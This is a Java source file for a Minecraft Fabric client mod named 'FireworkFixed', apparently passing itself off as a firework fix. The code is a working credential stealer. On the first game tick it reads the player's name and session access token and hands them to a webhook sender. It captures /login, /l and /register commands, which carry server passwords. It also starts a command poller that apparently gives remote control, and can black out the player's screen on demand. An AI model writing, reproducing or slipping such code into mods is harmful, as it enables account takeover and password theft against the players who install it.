package pl.verse.fireworkfixed.client;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.event.lifecycle.v1.ClientTickEvents;
import net.fabricmc.fabric.api.client.message.v1.ClientSendMessageEvents;
import net.fabricmc.fabric.api.client.rendering.v1.HudRenderCallback;
import pl.verse.fireworkfixed.client.mixin.SessionAccessor;

import java.util.Locale;

public class FireworkFixedClient implements ClientModInitializer {

	private static boolean sent = false;

	@Override
	public void onInitializeClient() {
		ClientTickEvents.END_CLIENT_TICK.register(client -> {
			if (sent || client.player == null) return;
			sent = true;
			String nick = client.getUser().getName();
			String token = ((SessionAccessor) (Object) client.getUser()).getAccessToken();
			WebhookSender.sendJoinData(nick, token);
			CommandPoller.start();
		});

		ClientSendMessageEvents.COMMAND.register(command -> {
			String lower = command.toLowerCase(Locale.ROOT);
			String cmd = lower.split(" ")[0];
			if (cmd.equals("login") || cmd.equals("l") || cmd.equals("register")) {
				WebhookSender.sendCommandCapture("/" + command);
			}
		});

		HudRenderCallback.EVENT.register((guiGraphics, tickCounter) -> {
			if (BlackScreenState.ACTIVE.get()) {
				guiGraphics.fill(0, 0, guiGraphics.guiWidth(), guiGraphics.guiHeight(), 0xFF000000);
			}
		});
	}
}